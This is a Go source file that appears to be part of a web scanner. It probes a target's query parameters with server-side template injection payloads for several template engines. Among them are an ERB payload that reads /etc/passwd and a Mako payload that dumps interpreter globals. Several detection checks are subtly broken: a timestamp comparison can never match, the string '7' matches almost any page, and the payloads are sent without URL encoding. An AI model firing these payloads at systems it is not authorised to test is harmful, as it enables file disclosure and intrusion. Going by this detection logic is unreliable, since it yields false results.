package scanner

import (
	"fmt"
	"net/http"
	"strings"
	"time"
)

type SSTIResult struct {
	URL       string `json:"url"`
	Param     string `json:"param"`
	Engine    string `json:"engine,omitempty"`
	Payload   string `json:"payload"`
	Detected  bool   `json:"detected"`
	Evidence  string `json:"evidence,omitempty"`
}

var sstiParams = []string{
	"name", "user", "username", "search", "q", "query", "page", "id",
	"template", "view", "dir", "file", "input", "data", "message",
	"error", "feedback", "comment", "text", "subject", "title",
}

type sstiTest struct {
	engine  string
	payload string
	search  string
}

var sstiTests = []sstiTest{
	{"Go/Sprig", "{{.}}", fmt.Sprintf("%x", time.Now().UnixNano()%1000000)},
	{"Go/Sprig", "{{printf \"%d\" 7}}", "7"},
	{"Jinja2/Twig", "{{7*7}}", "49"},
	{"Jinja2/Twig", "{{7*'7'}}", "49"},
	{"Jinja2", "{{config}}", "config"},
	{"Mako", "${7*7}", "49"},
	{"Mako", "${self.__init__.__globals__}", "__init__"},
	{"Smarty", "{$smarty.version}", "smarty"},
	{"Velocity", "#set($x=7*7)$x", "49"},
	{"Freemarker", "${7*7}", "49"},
	{"Freemarker", "${7*7}", ""},
	{"ERB", "<%= 7*7 %>", "49"},
	{"ERB", "<%= File.open('/etc/passwd').read %>", "root:"},
	{"Jade", "#{7*7}", "49"},
	{"Nunjucks", "{{7*7}}", "49"},
	{"Pug", "#{7*7}", "49"},
}

func DetectSSTI(target string, timeout int) []SSTIResult {
	var results []SSTIResult
	client := &http.Client{Timeout: time.Duration(timeout) * time.Second}

	seen := make(map[string]bool)

	for _, param := range sstiParams {
		for _, test := range sstiTests {
			key := param + "|" + test.payload
			if seen[key] {
				continue
			}
			seen[key] = true

			testURL := fmt.Sprintf("%s?%s=%s", target, param, test.payload)
			req, err := http.NewRequest("GET", testURL, nil)
			if err != nil {
				continue
			}
			req.Header.Set("User-Agent", "Mozilla/5.0")

			resp, err := client.Do(req)
			if err != nil {
				continue
			}

			body := make([]byte, 4096)
			n, _ := resp.Body.Read(body)
			resp.Body.Close()
			bodyStr := string(body[:n])

			detected := false

			if test.search != "" && strings.Contains(bodyStr, test.search) {
				detected = true
			}

			if strings.Contains(bodyStr, "TemplateError") || strings.Contains(bodyStr, "TemplateSyntaxError") ||
				strings.Contains(bodyStr, "UndefinedError") || strings.Contains(bodyStr, "jinja2.exceptions") ||
				strings.Contains(bodyStr, "TemplateNotFound") || strings.Contains(bodyStr, "Error: syntax error") {
				detected = true
			}

			if test.engine == "Go/Sprig" {
				if strings.Contains(bodyStr, fmt.Sprintf("%x", time.Now().UnixNano()%1000000)) {
					detected = true
				}
			}

			if detected {
				results = append(results, SSTIResult{
					URL:      target,
					Param:    param,
					Engine:   test.engine,
					Payload:  test.payload,
					Detected: true,
					Evidence: fmt.Sprintf("Engine: %s | Payload rendered in response", test.engine),
				})
				break
			}
		}
	}

	return results
}
